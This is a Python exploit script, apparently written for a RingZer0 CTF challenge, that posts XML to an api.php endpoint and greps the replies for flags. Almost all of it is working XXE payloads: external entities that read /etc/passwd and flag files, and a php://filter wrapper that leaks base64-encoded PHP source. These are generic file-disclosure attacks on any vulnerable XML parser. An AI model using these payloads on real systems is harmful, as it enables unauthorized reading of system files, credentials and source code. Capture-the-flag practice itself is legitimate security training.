#!/usr/bin/env python3
import http.client
import re
from urllib.parse import urlencode, urlparse

BASE = "http://challenges.ringzer0ctf.com:10085/"


def post_xml(label, xml):
    p = urlparse(BASE)
    body = urlencode({"xml": xml})
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(body)),
        "User-Agent": "codex-ctf-repro/1.0",
    }
    c = http.client.HTTPConnection(p.hostname, p.port, timeout=10)
    c.request("POST", "/api.php?xml", body=body, headers=headers)
    r = c.getresponse()
    data = r.read().decode("utf-8", "replace")
    c.close()
    print(f"=== {label} status={r.status} len={len(data)} ===")
    print(data[:2000])
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", data)
    if flags:
        print("FLAGS:", flags)
    print()
    return data


def main():
    probes = {
        "normal": "<date>Thu, 02 Jul 2026 21:38:30 +0000</date>",
        "entity-inline": '<!DOCTYPE x [<!ENTITY x "ENTITY_OK">]><date>&x;</date>',
        "passwd": '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><date>&xxe;</date>',
        "flag-root": '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///flag">]><date>&xxe;</date>',
        "flag-var-www": '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///var/www/html/flag">]><date>&xxe;</date>',
        "api-source": '<!DOCTYPE x [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=api.php">]><date>&xxe;</date>',
        "index-source": '<!DOCTYPE x [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><date>&xxe;</date>',
    }
    for label, xml in probes.items():
        post_xml(label, xml)


if __name__ == "__main__":
    main()
